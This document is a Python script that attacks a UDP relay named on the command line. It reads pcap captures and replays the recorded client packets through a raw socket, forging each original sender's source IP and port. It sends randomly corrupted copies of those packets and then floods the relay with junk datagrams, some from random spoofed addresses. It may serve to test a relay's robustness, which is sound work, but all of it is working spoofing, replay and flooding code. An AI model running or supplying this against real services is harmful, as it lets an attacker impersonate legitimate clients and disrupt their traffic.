import os, random, socket, struct, sys, time

RELAY = (sys.argv[1], int(sys.argv[2]))
CAPTURES = sys.argv[3:]
RANDOM = random.Random(1)


def recorded(path):
    with open(path, "rb") as f:
        data = f.read()
    if len(data) < 24 or struct.unpack_from("<I", data, 20)[0] != 1:
        sys.exit("attack: the capture must be a little-endian Ethernet pcap")
    at = 24
    while at + 16 <= len(data):
        size = struct.unpack_from("<I", data, at + 8)[0]
        frame = data[at + 16 : at + 16 + size]
        at += 16 + size
        if len(frame) < 42 or frame[12:14] != b"\x08\x00" or frame[23] != 17:
            continue
        ip = 14 + 4 * (frame[14] & 15)
        source, target = socket.inet_ntoa(frame[26:30]), socket.inet_ntoa(frame[30:34])
        from_port, to_port = struct.unpack_from("!HH", frame, ip)
        if to_port == RELAY[1]:
            yield (source, from_port), frame[ip + 8 :]


def checksum(header):
    total = sum(struct.unpack("!%dH" % (len(header) // 2), header))
    total = (total >> 16) + (total & 0xFFFF)
    return ~(total + (total >> 16)) & 0xFFFF


raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
own = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)


def spoof(source, payload):
    head = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 28 + len(payload), 0, 0, 64, 17, 0,
                       socket.inet_aton(source[0]), socket.inet_aton(RELAY[0]))
    head = head[:10] + struct.pack("!H", checksum(head)) + head[12:]
    udp = struct.pack("!HHHH", source[1], RELAY[1], 8 + len(payload), 0)
    raw.sendto(head + udp + payload, (RELAY[0], 0))


def changed(payload):
    out = bytearray(payload)
    kind = RANDOM.randrange(4)
    if kind == 0:
        out[RANDOM.randrange(len(out))] ^= 1 << RANDOM.randrange(8)
    elif kind == 1:
        del out[RANDOM.randrange(len(out)) :]
    elif kind == 2:
        out += os.urandom(RANDOM.randrange(1, 600))
    else:
        out[RANDOM.randrange(len(out))] = RANDOM.randrange(256)
    return bytes(out)


def sample(path, per_type):
    found = {}
    for source, payload in recorded(path):
        if payload:
            found.setdefault(payload[0], []).append((source, payload))
    for kind in sorted(found):
        yield from RANDOM.sample(found[kind], min(per_type, len(found[kind])))


packets = [packet for path in CAPTURES for packet in sample(path, 300)]
if not packets:
    sys.exit("attack: nothing recorded")
kinds = sorted({p[0] for _, p in packets})
sent = 0
for source, payload in packets:
    spoof(source, payload)
    own.sendto(payload, RELAY)
    for _ in range(4):
        spoof(source, changed(payload))
    sent += 6
    if sent % 600 == 0:
        time.sleep(0.01)
end = time.time() + 10
while time.time() < end:
    for _ in range(200):
        size = RANDOM.choice((0, 1, 15, 16, 32, 72, 80, 120, 176, 1452, 1453, 2048, 9000))
        junk = bytearray(os.urandom(size))
        if size >= 2:
            junk[0], junk[1] = RANDOM.randrange(16), 0
        own.sendto(bytes(junk), RELAY)
        source = ("203.0.113.%d" % RANDOM.randrange(1, 255), RANDOM.randrange(1, 65536))
        spoof(source, bytes(junk[:1400]))
        sent += 2
    time.sleep(0.005)
print("attack: %d datagrams, replayed %d recorded packets of types %s" % (sent, len(packets), kinds))
